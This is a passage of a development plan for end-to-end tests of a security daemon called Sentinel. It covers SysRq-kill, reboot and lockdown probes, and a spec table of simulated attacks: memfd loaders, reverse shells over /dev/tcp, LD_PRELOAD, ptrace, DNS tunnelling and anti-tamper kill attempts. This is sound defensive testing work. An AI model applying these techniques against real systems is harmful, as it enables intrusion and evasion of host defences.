    g.stop_beacon()
    row = g.begin("500")
    time.sleep(5)
    accepted = net.beacon.accepted
    out = g.shell.check(sh(driver("budget.py", "--seconds", "60")), 180)
    m = json.loads(out.splitlines()[-1])
    row.pids.add(m["reader_pid"])
    (CONFIG.workdir / "budget.json").write_text(json.dumps({**m, "cpu_percent": cpu_percent(m)}, indent=2) + "\n")
    assert net.beacon.accepted == accepted, "the beacon still connects: the daemon is not idle"
    problems = budget_problems(m)
    assert not problems, "\n".join(problems)
    g.watch.absent(row)
```

- [ ] **Step 3: Run the unit tests and collect the suite**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `88 passed`.

Run: `$PYTEST -p no:cacheprovider --collect-only -q tests/e2e/test_sentinel.py | tail -n 1`
Expected: `22 tests collected …`.

- [ ] **Step 4: Commit**

```bash
make check
git add tests/e2e/test_sentinel.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): the gauntlet's budget row, rings included (S5 §4.3 step 5)

The idle daemon's CPU from its unit cgroup over 60 s and its RSS with the
anon/file/shmem breakdown (the EVENTS and COMMITS ring mappings count as file
pages), against §13 unchanged; the numbers are kept in budget.json.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 23: Crash → lockdown → unclean restart, through SysRq-i

**Files:**
- Modify: `tests/e2e/test_sentinel.py` (append section 6)
- Modify: `tests/e2e/test_gauntlet_unit.py` (`GAUNTLET_ROWS`)

s4-v2 4.3 step 6: "a `/run` drop-in sets `RestartSec=20`; `kernel.sysrq=64`; QMP `send-key alt-sysrq-i` (the kernel SIGKILLs every process but PID 1). A probe unit armed beforehand with `Restart=always`, `RestartSec=0` comes back first, reads the kill time it recorded, and at ~7 s after it checks that an exec off `/usr` and a connect to the host fail with EPERM (positive controls ran before the kill); it writes one JSON line to the console. After the daemon's restart: a critical `unclean-restart` and `lockdown-gap` with both counts, the restart ran from its snapshot, and `sentinel verify` passes. The harness logs back in over serial; the global invariants end here." Binding amendments 8 and 9: the probe runs `PrivateTmp=yes`, `ProtectSystem=strict` (the PrivateTmp-from-`/usr` re-check during the lockdown) under a name without the row's token. The restart's snapshot is proven by its journal line and by the absence of `restart-snapshot-missing` and `restart-config-ignored` (test_306 changed only the live config, not `/etc`).

**Risky (binding amendment 11):** SysRq-i kills the harness's shells, the getty, journald, logind, dbus-broker, polkit and the user manager, and raises the console loglevel to 8. The probe quiets the console first thing after its restart; the harness waits for the probe's `GAUNTLET-SYSRQ` line (≥ 7 s after the kill), sends a CR for a fresh prompt and logs in as at boot. If the login fails, the `SerialTimeout` names the console's last output: read it and `build/e2e/gauntlet/serial.log` before changing anything (superpowers:systematic-debugging).

- [ ] **Step 1: Extend the list**

Append to `GAUNTLET_ROWS`:

```python
    "test_600_sysrq_kills_the_daemon_and_the_lockdown_holds_until_its_restart",
```

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k spec_4_3s_rows`
Expected: FAIL.

- [ ] **Step 2: Add the row**

Append to `tests/e2e/test_sentinel.py`:

```python
# --- 6. Crash → lockdown → unclean restart -------------------------------------------------


def test_600_sysrq_kills_the_daemon_and_the_lockdown_holds_until_its_restart(g: Gauntlet, net: HostNet) -> None:
    """(4.3 step 6) The one real kill of the release daemon: SysRq-i SIGKILLs every process but
    PID 1 and passes no task_kill hook (S5 §1.8's physical-access residual, used on purpose:
    root raises kernel.sysrq to 64 and QEMU presses alt+SysRq+i). A /run drop-in holds the
    restart off for 20 s. The probe (PrivateTmp, ProtectSystem: a namespace copy) ran its
    positive controls before the kill, came back at once, and at 7 s after the kill found its
    copy of /usr/bin/true and a connect to the host refused with EPERM and /usr/bin/true itself
    allowed; the host accepted only the control. After the restart — from this boot's snapshot
    — a critical unclean-restart and a lockdown-gap with both counts, and sentinel verify
    passes. The harness logs in again over serial; the global invariants end here."""
    shell = g.shell
    g.invariants = None
    old = g.daemon_props()
    assert old["NRestarts"] == "0", old
    row = g.begin("600")
    g.install_restart_dropin()
    shell.check(f"rm -rf {PROBE_DIR} && mkdir -p {PROBE_DIR} && install -m 0644 {DRIVERS}/sysrq_probe.py {PROBE_DIR}/")
    probe = [
        "/usr/bin/python3", "-I", f"{PROBE_DIR}/sysrq_probe.py", "--dir", PROBE_DIR, "--host", HOST_IP,
        "--port", str(net.probe.port), "--probe-at", "7",
    ]
    shell.check(
        system_unit_cmd(
            probe,
            unit=SYSRQ_PROBE.removesuffix(".service"),
            properties=["Restart=always", "RestartSec=0", "PrivateTmp=yes", "ProtectSystem=strict", f"ReadWritePaths={PROBE_DIR}"],
        )
    )
    wait_until(lambda: shell.run(f"test -s {PROBE_DIR}/alive").rc == 0, 30, "the SysRq probe never armed")
    controls = json.loads(shell.check(f"cat {PROBE_DIR}/state.json"))["controls"]
    assert controls == {"copy": 0, "usr": 0, "connect": 0}, controls
    assert net.probe.accepted == 1
    assert shell.check("sysctl -n kernel.sysrq") == "0", "the hardening default (base/sysctl.d)"
    shell.check("sysctl -w kernel.sysrq=64")
    assert shell.check("sysctl -n kernel.sysrq") == "64", "kernel.sysrq is not writable"

    qmp = g.machine.vm.qmp()
    try:
        qmp.send_key("alt", "sysrq", "i")
    finally:
        qmp.close()
    g.machine.shell = None
    g.machine.serial.expect(r"GAUNTLET-SYSRQ \{[^\r\n]*\}", 120)
    shell = g.relogin()

    def back() -> bool:
        props = g.daemon_props()
        return (
            props["MainPID"] not in ("0", old["MainPID"])
            and props["ActiveState"] == "active"
            and shell.run(f"cat {STATE}").output == "ok"
        )

    wait_until(back, 90, f"sentineld did not come back {RESTART_SEC} s after the kill")
    result = json.loads(shell.check(f"cat {PROBE_DIR}/result.json"))
    problems = sysrq_problems(result, restart_sec=RESTART_SEC)
    assert not problems, "\n".join(problems) + f"\n{result}"
    assert net.probe.accepted == 1, "the host accepted a connection during the gap"
    hits = g.watch.wait(
        row,
        [Expect("unclean-restart", where=since_beat_in(15_000, 90_000)), Expect("lockdown-gap", where=gap_in(15_000, 90_000))],
        timeout=60,
    )
    counts = hits["lockdown-gap"][0]["event"]["counts"]
    assert counts["connect"] >= 1 and counts["exec"] >= 1, counts
    assert g.daemon_props()["NRestarts"] == "1"
    journal = shell.check(f"journalctl -b -u {UNIT} --no-pager -o cat")
    assert f"sentineld: restart: running from this boot's snapshot (generation {GEN})" in journal, journal[-2000:]
    g.watch.absent(
        row,
        [Expect(rule, where=lambda a: True) for rule in ("restart-snapshot-missing", "restart-config-ignored")],
        settle=0,
    )
    assert "alert chain is intact" in shell.check("sentinel verify")
    shell.run(f"systemctl stop {SYSRQ_PROBE}; rm -f {DROPIN}; systemctl daemon-reload; sysctl -w kernel.sysrq=0")
```

- [ ] **Step 3: Run the unit tests and collect the suite**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `88 passed`.

Run: `$PYTEST -p no:cacheprovider --collect-only -q tests/e2e/test_sentinel.py | tail -n 1`
Expected: `23 tests collected …`.

- [ ] **Step 4: Commit**

```bash
make check
git add tests/e2e/test_sentinel.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): SysRq-i kills the release daemon; the lockdown holds until its restart (S5 §4.3 step 6)

kernel.sysrq=64 and QMP's alt+SysRq+i: the kernel SIGKILLs every process but
PID 1, past task_kill. A probe that comes back at once finds an exec off /usr
and a connect refused at 7 s and /usr allowed in its namespace copy; the
restart, held to 20 s, runs from the snapshot and reports unclean-restart and
lockdown-gap with both counts. The harness logs in again over serial.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 24: The exitrd generator is masked (open question 12a, default)

**Files:**
- Modify: `manifest/manifest.toml` (`[services] mask`)
- Modify: `aios-cli/crates/aios-manifest/tests/default_manifest.rs` (one test after `default_manifest_masks_soft_reboot`)

Binding amendment 12a: s4-v2 4.3 step 7 asserts `/run/initramfs/shutdown` absent "(an exitrd added later trips this)", and §2.8 says AIOS ships no exitrd — but mkinitcpio's `mkinitcpio-generate-shutdown-ramfs.service`, wanted by `reboot`/`poweroff`/`halt`/`kexec.target`, builds one at every shutdown from the config `20-mkinitcpio.conf` creates at boot. Inside the exitrd PID 1 runs a *copy* of systemd-shutdown, which neither §1's guard (unmounts, signals) nor the lockdown (execs) exempts. The default makes §2.8 true: mask the generator in the default manifest, where every unit choice lives (`[services] mask`, as for `systemd-soft-reboot.service`). systemd-shutdown then finishes the shutdown itself (the root remounted read-only), as on any system without an exitrd. **If the controller chooses the alternative, skip this task and change Task 25's `exitrd` assertion to expect `True` and the pivot, as 12a describes.**

- [ ] **Step 1: Write the failing test**

In `aios-cli/crates/aios-manifest/tests/default_manifest.rs`, add after `default_manifest_masks_soft_reboot`:

```rust
#[test]
fn default_manifest_masks_the_exitrd_generator() {
    // S5 §4 (open question 12a): mkinitcpio builds /run/initramfs/shutdown at every
    // reboot, and in it PID 1 runs a copy of systemd-shutdown that neither the
    // self-guard nor the lockdown exempts. Without it systemd-shutdown finishes the
    // shutdown itself (S5 §2.8).
    let m = parse_ok(&substitute(&template(), ""));
    assert!(
        m.services
            .mask
            .iter()
            .any(|u| u == "mkinitcpio-generate-shutdown-ramfs.service"),
        "{:?}",
        m.services.mask
    );
}
```

- [ ] **Step 2: Run it and see it fail**

Run: `cd aios-cli && cargo test -p aios-manifest --test default_manifest default_manifest_masks_the_exitrd_generator`
Expected: FAIL — the assertion prints `["systemd-soft-reboot.service"]`.

- [ ] **Step 3: Mask it**

In `manifest/manifest.toml`, replace

```toml
mask    = ["systemd-soft-reboot.service"]
```

with

```toml
# mkinitcpio builds an exitrd at every reboot (/run/initramfs/shutdown); in it PID 1 runs a
# copy of systemd-shutdown that Sentinel's self-guard and lockdown do not exempt. Without
# it systemd-shutdown remounts the root read-only and finishes itself (S5 §2.8, §4.5).
mask    = ["systemd-soft-reboot.service", "mkinitcpio-generate-shutdown-ramfs.service"]
```

- [ ] **Step 4: Run the tests**

Run: `cd aios-cli && cargo test --workspace --all-features`
Expected: PASS, `default_manifest_masks_the_exitrd_generator` and `default_manifest_masks_soft_reboot` among them.

- [ ] **Step 5: Commit**

```bash
make check
git add manifest/manifest.toml aios-cli/crates/aios-manifest/tests/default_manifest.rs
git commit -F - <<'MSG'
fix(manifest): mask mkinitcpio's exitrd generator (S5 §4, open question 12a)

mkinitcpio builds /run/initramfs/shutdown at every reboot; in it PID 1 runs a
copy of systemd-shutdown that neither the self-guard nor the lockdown exempts,
so after a lockdown it could not unmount the pins' bpffs or run what it
brought. Masked, systemd-shutdown finishes the shutdown itself, as S5 §2.8
assumed; the gauntlet's reboot row asserts no exitrd.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 25: A clean reboot with the shutdown lockdown probe

**Files:**
- Modify: `tests/e2e/test_sentinel.py` (`SHUTDOWN_STALL`; append section 7)
- Modify: `tests/e2e/test_gauntlet_unit.py` (`GAUNTLET_ROWS`, now complete)

s4-v2 4.3 step 7: "a `DefaultDependencies=no` transient service that ignores SIGTERM and holds `/dev/ttyS0` probes after `systemd-shutdown`'s broadcast: at ~1 s exec off `/usr` and a connect succeed, at ~7 s both fail with EPERM; it prints one JSON line. Assert no stall, `/run/initramfs/shutdown` absent (an exitrd added later trips this), the next boot is the expected generation with Sentinel `ok`, and the only `medium`+ alerts of the shutdown are none (`exe-on-root-gone` is `low` since §3)." The probe's slice (`gauntletprobe.slice`, `DefaultDependencies=no`, written under `/run/systemd/system`) keeps the manager from stopping it, as `aios_sentinel.slice` does for the daemon. The expected generation is gen-1 (no row applies). The shutdown's alerts are the window from the guest's clock just before `systemctl reboot` to the next boot's start (binding amendment 7). A stalled stop job takes 90 s; the probe's line comes ~7 s after the broadcast, so the bound is 60 s from `systemctl reboot`.

**Risky (binding amendment 11):** the early positive control needs the network still configured after NetworkManager stopped, and `systemd-shutdown` must wait for the probe (it waits up to 90 s for the processes it signalled). A wrong assumption shows as a failed early control or a missing `GAUNTLET-SHUTDOWN` line, never as a pass.

- [ ] **Step 1: Complete the list**

Append to `GAUNTLET_ROWS`:

```python
    "test_700_a_clean_reboot_holds_the_lockdown_after_the_final_broadcast",
```

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k spec_4_3s_rows`
Expected: FAIL.

- [ ] **Step 2: Add the row**

In `tests/e2e/test_sentinel.py`, after the `NOW_LINE = …` line, add:

```python
# test_700: a shutdown stalled on a stop job takes systemd's 90 s DefaultTimeoutStopSec; a
# clean one in this VM, the probe's ~7.5 s included, well under a minute.
SHUTDOWN_STALL = 60
```

and append:

```python
# --- 7. Clean reboot with the lockdown probe -----------------------------------------------


def test_700_a_clean_reboot_holds_the_lockdown_after_the_final_broadcast(g: Gauntlet, net: HostNet) -> None:
    """(4.3 step 7) A DefaultDependencies=no probe in a slice the shutdown does not stop lives
    until systemd-shutdown's final broadcast, ignores its SIGTERM, and finds at ~1 s an exec off
    /usr and a connect to the host allowed (the daemon, which exited on its own SIGTERM, beat
    under 1.5 s before) and at ~7 s both refused with EPERM; no exitrd was built (open question
    12a). The shutdown does not stall. The next boot is gen-1 with Sentinel ok and quiet, and
    the shutdown itself raised nothing of severity medium or above (exe-on-root-gone is low
    since S5 §3)."""
    shell = g.shell
    g.row = g.begin("700")
    d = SHUTDOWN_DIR
    shell.check(f"rm -rf {d} && mkdir -p {d} && install -m 0644 {DRIVERS}/shutdown_probe.py {d}/")
    shell.check(
        "printf '[Unit]\\nDescription=gauntlet: a slice the shutdown does not stop\\nDefaultDependencies=no\\n'"
        f" >/run/systemd/system/{PROBE_SLICE} && systemctl daemon-reload"
    )
    probe = [
        "/usr/bin/python3", "-I", f"{d}/shutdown_probe.py", "--dir", d, "--host", HOST_IP,
        "--port", str(net.shutdown.port), "--tty", "/dev/ttyS0",
    ]
    shell.check(
        system_unit_cmd(
            probe, unit=SHUTDOWN_PROBE.removesuffix(".service"), slice_=PROBE_SLICE, properties=["DefaultDependencies=no"]
        )
    )
    wait_until(lambda: shell.run(f"test -e {d}/armed").rc == 0, 30, "the shutdown probe never armed")
    assert shell.check(unit_prop_cmd(SHUTDOWN_PROBE, "Slice")) == PROBE_SLICE
    reboot_at = shell.check("date -u +%Y-%m-%dT%H:%M:%S.%3NZ")

    started = time.monotonic()
    shell.send_only("systemctl reboot")
    g.machine.shell = None
    line = g.machine.serial.expect(r"GAUNTLET-SHUTDOWN (\{[^\r\n]*\})", 180)
    shutdown_s = time.monotonic() - started
    result = json.loads(line.group(1))
    problems = shutdown_problems(result)
    assert not problems, "\n".join(problems) + f"\n{result}"
    assert shutdown_s < SHUTDOWN_STALL, f"the probe reported {shutdown_s:.0f} s after systemctl reboot: a stop job stalled"
    assert net.shutdown.accepted == 1, "the host accepted a connection after the lockdown armed"

    shell = g.machine.boot()
    assert g.machine.gen() == 1
    assert_sentinel_running(shell)
    g.mount_assets()
    loud = parse_alerts(shell.check(sh(driver("alerts.py", "window", reboot_at, "boot", "--min", "medium")), 60))
    assert not loud, f"the shutdown raised alerts of severity medium or above:\n{summarize(loud)}"
    g.row = None
    g.assert_quiet("in the boot after the reboot")
```

- [ ] **Step 3: Run the unit tests and collect the suite**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `88 passed`.

Run: `$PYTEST -p no:cacheprovider --collect-only -q tests/e2e/test_sentinel.py | tail -n 1`
Expected: `24 tests collected …`.

Run: `make check`
Expected: PASS (`make e2e-unit`: 45 harness tests and 88 gauntlet tests, `133 passed`).

- [ ] **Step 4: Commit**

```bash
git add tests/e2e/test_sentinel.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): a clean reboot holds the lockdown after the final broadcast (S5 §4.3 step 7)

A probe the shutdown does not stop takes systemd-shutdown's broadcast as time
zero: at ~1 s an exec off /usr and a connect succeed, at ~7 s both fail with
EPERM, and no exitrd was built. No stall; the next boot is gen-1, ok and quiet,
and the shutdown raised nothing medium or above.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 26: Full verification on the installed system, the known limits, the spec updates

**Files:**
- Modify: `docs/superpowers/specs/2026-12-02-sentinel-s5-design.md` (new §4.5 at the end)
- Modify: `docs/superpowers/specs/2026-11-12-sentinel-core-design.md` (§14 layer row, gauntlet paragraph and table; §15 layout line; new §17.11 at the end)

The gauntlet runs only on an installed ISO: build it from this branch, run both suites, rerun the gauntlet alone, then record what the run showed — s4-v2 4.4: "§14's table: the simulated beacon replaces the Sliver row and its `make tools` fetch; `man` leaves the benign workload; the virtio keyboard and QMP become explicit; the new rows are added. §17 gets the S5 amendments."

- [x] **Step 1: The spec's §4 is s4-v2**

Run: `grep -n '^### 4\.' docs/superpowers/specs/2026-12-02-sentinel-s5-design.md`
Expected: `### 4.0 Fix first: the slice refuses a manual stop`, `### 4.1 Harness`, `### 4.2 Assertions`, `### 4.3 Order`, `### 4.4 Spec updates` (binding amendment 2). If the pre-council §4 is still there, replace it first: from `## 4. End-to-end gauntlet (S5b)` to the end of the file with `build/s5-staging/s4-v2.md`, in its own commit `docs(sentinel): S5 §4 as revised by the council re-run of 2026-12-04`.

- [x] **Step 2: The whole check and the VM scenarios**

Run: `make check`
Expected: PASS — fmt, clippy and tests for both Rust workspaces, the eBPF build, shellcheck (the three driver scripts included), bats (`sentinel-pkgbuild.bats` 15 tests), unit-check, and `make e2e-unit` (`133 passed`; one skip without xorriso).

Run: `cd sentinel && cargo run -q -p xtask -- vmtest all 2>&1 | cat > ../build/s5-4-vmtest.log; tail -3 ../build/s5-4-vmtest.log; cd ..`
Expected: `66/66 scenarios passed` (this plan changes nothing under `sentinel/`; the gate proves the tree the ISO is built from).

- [x] **Step 3: Build the ISO from this branch**

Run: `PATH="$PWD/build/hosttools/bin:$PWD/build/hosttools/root/usr/bin:$PATH" make iso SUDO=`
Expected: mkarchiso finishes, and `ls -t out/aios-*.iso | head -n1` names an ISO built now (unprivileged build, archiso ≥ 89 from `build/hosttools`).

- [x] **Step 4: Both suites**

Run: `make e2e 2>&1 | tee build/e2e-run.log | tail -n 60`
Expected: the base suite `9 passed`, then the gauntlet `24 passed`; `build/e2e/gauntlet/budget.json` exists; the gauntlet's disk (`build/e2e/gauntlet/disk.qcow2`) was deleted after the pass. A `serial-attempt<N>.log` in either workdir means an install started over on a network step: say so in the PR.

If a row fails: read `build/e2e/gauntlet/dumps/<test>.txt` and `build/e2e/gauntlet/serial.log`, and use superpowers:systematic-debugging before changing anything. A harness defect (a wrong expectation, a quoting slip, a timing bound) is fixed in `tests/e2e/` with a unit test in `test_gauntlet_unit.py` that shows it first. A Sentinel defect a row found is fixed on this branch with a test at the lowest layer that shows it (a `cargo test`, or a VM scenario in `sentinel/tests/vm/` run with `cd sentinel && cargo run -q -p xtask -- vmtest <name>`), in its own commit, before the row is rerun; rebuild the ISO after a change to anything it installs. The budget row's failure (binding amendment 11) and a design question a row raises go to the controller instead.

- [x] **Step 5: The gauntlet alone**

Run: `make e2e-gauntlet 2>&1 | tail -n 40`
Expected: `24 passed` on a fresh install.

- [x] **Step 6: Record §4.5 in the S5 spec**

Print the measured budget:

```bash
python3 -c 'import json; m = json.load(open("build/e2e/gauntlet/budget.json")); print(f"idle CPU {m[\"cpu_percent\"]:.2f} % of one core over {m[\"wall_s\"]:.0f} s; RSS {m[\"rss_kib\"] / 1024:.1f} MiB (anon {m[\"rss_anon_kib\"] / 1024:.1f}, file {m[\"rss_file_kib\"] / 1024:.1f}, shmem {m[\"rss_shmem_kib\"] / 1024:.1f})")'
```

In `docs/superpowers/specs/2026-12-02-sentinel-s5-design.md`, append at the end of the file, with the line the command printed in place of `<budget>`:

```markdown
### 4.5 Implementation notes and known limits

Recorded at the end of S5b (plan `docs/superpowers/plans/2026-12-04-sentinel-s5-4-e2e-gauntlet.md`),
checked against the code at the end of §4. Where the harness differs from 4.1–4.4, the
reason is here.

*As built.*

- **A fresh install per run.** The gauntlet's module fixture installs the newest ISO into
  `build/e2e/gauntlet/` through the base suite's install (`install_from_iso`), then runs rows
  1–6 in its first boot and row 7 across one reboot. An install that failed at a step that
  downloads (the preflight's mirror check, the bootstrap) starts over on a fresh disk, at most
  three attempts, each transcript kept as `serial-attempt<N>.log`; nothing else is retried.
  No row touches the package mirrors.
- **The gauntlet's VM** has a virtio keyboard and a QMP socket on every boot; the base
  suite's command line is unchanged.
- **Alerts are read through `sentinel alerts --json`**: since §2.6 `ListAlerts` serves the
  whole store, so a restart forgets nothing. A guest driver asks from a minute before the
  cursor's timestamp (alerts are stamped when raised and may be stored a little out of time
  order) and keeps what follows the cursor's hash, one compact line each. Alerts carry no
  boot id: "this boot" is `ts ≥` the boot's start (`btime`), the shutdown the window from the
  guest's clock before `systemctl reboot` to the next boot's start.
- **User rows run in a scope** of the user's own manager: a transient user service runs
  `systemd-run --user --scope`, so a frozen row has no §2.3 deadline (its record shows the
  scope and `deadlineNs: null`); the quiet start checks the line lands there.
- **The live-config row uses `sentinel load-generation`** with the booted generation's rules
  and an edited `sentinel.toml`: `aios apply` would `pacman -Syu`. The daemon words
  `[sentinel] lockdown_after 5s → 10s (after reboot)` and
  `[sentinel] service_freeze_timeout 30s → 10s (now)`, and the next frozen service dies at
  10 s.
- **The PrivateTmp-from-`/usr` re-check during a lockdown is the SysRq probe's**
  (`PrivateTmp=yes`, `ProtectSystem=strict`): `/usr/bin/true` ran during the gap, its copy in
  `/run` was refused. Outside a lockdown the same service shape matches `exec-tmp` from its
  `/tmp` and raises nothing from `/usr`.
- **The global invariants** (`NRestarts=0`, the same `MainPID` and start time, no
  `unclean-restart`, `sensor-overflow` or `lockdown-gap`) are checked in every row's
  teardown until the SysRq row; a breach fails that row once.
- **The exitrd generator is masked** in the default manifest (mkinitcpio built
  `/run/initramfs/shutdown` at every reboot, where PID 1 runs a copy of systemd-shutdown that
  neither the guard nor the lockdown exempts); the reboot row's probe asserts no exitrd at the
  broadcast.
- §13's budget, measured idle after the gauntlet: <budget>.

*Known limits and accepted costs.*

- **Dependency stop jobs.** `RefuseManualStop` refuses a stop asked for by name — of the unit,
  and since 4.0 of its slice — not one another unit's start pulls in: a transient unit with
  `Conflicts=aios-sentinel.service` (or the slice) still enqueues the stop. The manager's
  SIGTERM and SIGKILL are refused, the unit ends `failed`, and the daemon runs on guarding but
  unsupervised: a later crash is not restarted, and the lockdown then holds until a reboot.
  Root only; no row runs it (it would leave the unit failed for every later row).
- **A scope's only process cannot be released.** A freeze empties the scope, systemd stops it
  and removes its cgroup, and `Release` has nowhere to return the process: it thaws it, fails
  to move it, and fails to remove the quarantine. The gauntlet's reverse shells are children
  of their scope's first process, as from a terminal (plan open question 12d).
- **SysRq.** Once root raises `kernel.sysrq` to include 64, SysRq-i — a keyboard's, or a
  hypervisor's — kills the release daemon with no hook (§1.8's physical-access residual; the
  gauntlet uses it on purpose). `/proc/sysrq-trigger` stays refused.
- **Boot filtering by timestamp.** A clock step between a boot's start and a read misfiles the
  alerts at the boundary.
- **One `ListAlerts` reply is at most 16 MiB** (`MAX_REPLY`): a store past that cannot be
  listed whole; the driver narrows every read with `--since`.
- **The DNS row** sets link DNS by hand; NetworkManager may rewrite it on a DHCP renewal in
  the middle of the row (not observed).
- **The shutdown probe** relies on the network staying configured after NetworkManager stops
  and on `systemd-shutdown` waiting for the processes it signalled (up to 90 s).
- **The user's module autoloads** load whatever `net-pf-N` modules the kernel finds; each run
  installs afresh, so they do not accumulate.
- **The gauntlet's VM differs from the base suite's** by its keyboard and QMP socket; the base
  suite's boots are not covered by the input rows.
```

- [x] **Step 7: Update the core spec — §14, §15, §17.11**

Write `build/s5-4-section14.md` (the new §14 gauntlet paragraph and table):

```markdown
**E2E gauntlet** (S5 §4). `tests/e2e/test_sentinel.py` is a suite of its own: it installs the newest ISO into a VM of its own (`build/e2e/gauntlet/`, with a virtio keyboard and a QMP socket), attaches a read-only CD-ROM image (xorriso) holding static test helpers built on the host, the simulated beacon and guest drivers, and runs every row in that installation. Each row asserts its alert by rule id and its own pid or token, after a cursor, and its effect; after every row until the SysRq row the daemon it started with must still run, never restarted. User rows run in a scope of the test user's own manager.

| Technique | Expected |
|---|---|
| Quiet start: Secure Boot `enabled (user)`, lockdown `[integrity]`; a benign workload (`git clone` of the manifest repo, `journalctl`, `usbguard list-rules`) | no alert of severity `medium` or above in this boot |
| memfd loader (`memfd_create` + `fexecve`) | `exec-memfd`, denied |
| Binary copied to `/dev/shm` and run; the same inside `unshare -Urm` | `exec-shm`, denied |
| Binary run from `/tmp`, from `/var/tmp`, from a btrfs subvolume nested under `/var/tmp` | `exec-tmp`, would-deny, still runs |
| Unlinked `O_TMPFILE` executed through `/proc/self/fd` | `exec-deleted`, denied |
| `bash -i` with stdio on a TCP socket to the host (`/dev/tcp`), and a Python pty shell | `reverse-shell`, frozen (no deadline: a scope); `release` and `kill` work |
| `LD_PRELOAD=…` and `LD_AUDIT=…` (a library outside `/usr`) on `/usr/bin/true` | `ld-preload` |
| Root ptrace attach to an unrelated process | `ptrace-other` |
| Open `/dev/input/event*` (QEMU's virtio keyboard), `/dev/uinput` | `input-read`, `uinput-open` |
| Listener on `0.0.0.0` as the user | `user-listener` |
| Write through a symlink into `~/.config/autostart/` (a read-only bind) | `persistence-write` |
| 50 high-entropy subdomain lookups, resolved pointed at a host stub | `dns-tunnel` |
| Simulated beacon (a static binary from the repository, run from `/tmp`, one connect to the host every 5 s ± 10 %) | `exec-tmp` (would-deny) and the beacon detector; the host accepted ≥ 6 connections |
| A `PrivateTmp=yes`, `ProtectSystem=strict` service: exec from its `/tmp`, from `/usr` | `exec-tmp` would-deny; nothing |
| `modprobe` of a `/usr` module as root; a user's socket of an unloaded family | nothing; `module-autoload-user` |
| A reverse shell as a `system.slice` service | frozen, killed at `service_freeze_timeout` (`quarantine-expired`) |
| `sentinel load-generation` shortening `service_freeze_timeout`, lengthening `lockdown_after` | `(now)` and `(after reboot)`; `config-changed`; the next frozen service dies at the new timeout |
| Refusal sweep (22 cases): `kill -9`; `systemctl kill -s KILL`/`TERM`; `systemctl stop` of the unit and its slice; `cgroup.kill`/`cgroup.freeze`/`memory.max` on its cgroup and slice; moving it; `oom_score_adj`; ptrace attach; a BPF fd by id; `BPF_OBJ_GET`; a kprobe load; bpffs unmount; a write to, a hardlink of, a bind-mount write into, and `chattr +i` on the alert store | each refused, with a critical `self-guard` alert or, for the stops, by systemd with none; the daemon untouched |
| Budget, idle, after the beacon stops | CPU and RSS within §13 |
| SysRq-i through QMP (`kernel.sysrq=64`), the restart held off 20 s | during the gap a connect to the host and an exec off `/usr` fail with EPERM and `/usr` runs in a namespace copy; after the restart `unclean-restart` and `lockdown-gap` with both counts; `sentinel verify` passes |
| Clean reboot, a probe outliving the daemon to `systemd-shutdown`'s broadcast | at ~1 s an exec off `/usr` and a connect succeed, at ~7 s both fail with EPERM; no exitrd; no stall; the next boot quiet |

Nothing is fetched: the simulated beacon replaces the Sliver implant and its `make tools` download (S5 §0).
```

and `build/s5-4-section17.md`, with the same `<budget>` line:

```markdown
### 17.11 S5 outcomes (hardening and the end-to-end gauntlet)

Recorded at the end of S5 (spec `2026-12-02-sentinel-s5-design.md`; plans
`docs/superpowers/plans/2026-12-02-sentinel-s5-1-self-protection.md`,
`2026-12-03-sentinel-s5-2-daemon-lifecycle.md`, `2026-12-04-sentinel-s5-3-detection-accuracy.md`,
`2026-12-04-sentinel-s5-4-e2e-gauntlet.md`). Each section records its own notes and limits
(S5 §1.8, §2.8, §3.9, §4.5); this is what S5 changed here.

- §8.2's self-guard keys every exemption on an exec-time trust mark, guards Sentinel's BPF
  objects, bpffs, its cgroup and its slice, and keys files by filesystem identity, so
  hardlinks, bind mounts and mount namespaces cannot dodge it; the kill switches and the kill
  routes past task_kill are refused (S5 §1). §8.3's lockdown exempts PID 1 as systemd-shutdown;
  the manager never stops the daemon (its unit and, since S5 §4.0, its slice refuse a manual
  stop), SIGTERM is obeyed only from systemd-shutdown, quarantines survive restarts and a
  service's is killed at a deadline, a restart runs from its boot's snapshot, and live config
  only tightens (S5 §2). `exe_on` and the lockdown match filesystems, exec rules run on one
  exec-commit record, refused writes match the refusing mount, `/var/tmp` is a subvolume of
  its own, and `/usr` module loads are silent (S5 §3).
- §14's gauntlet is a suite of its own on a fresh install, not in the Base ISO suite's VM; the
  simulated beacon replaces the Sliver implant and nothing is fetched; the release daemon's
  one real kill is SysRq-i, which the gauntlet uses on purpose (S5 §0, §4).
- The default manifest masks mkinitcpio's exitrd generator (S5 §4.5).
- The gauntlet passed its 24 rows on the installed system under Secure Boot and
  `lockdown=integrity`, the Base ISO suite its 9 steps. §13's budget, measured idle after the
  gauntlet: <budget>.
```

Then run from the repository root:

```bash
python3 - <<'PY'
import pathlib
spec = pathlib.Path("docs/superpowers/specs/2026-11-12-sentinel-core-design.md")
text = spec.read_text()
old_row = "| E2E | `tests/e2e/test_sentinel.py`, same VM run, after the Base ISO tests | below |"
new_row = "| E2E | `tests/e2e/test_sentinel.py`, a suite of its own on a fresh install (`make e2e` after the Base ISO tests, `make e2e-gauntlet` alone) | below |"
assert text.count(old_row) == 1
text = text.replace(old_row, new_row)
a = text.index("**E2E gauntlet.**")
end = "through its operator interface before the VM boots.\n"
b = text.index(end, a) + len(end)
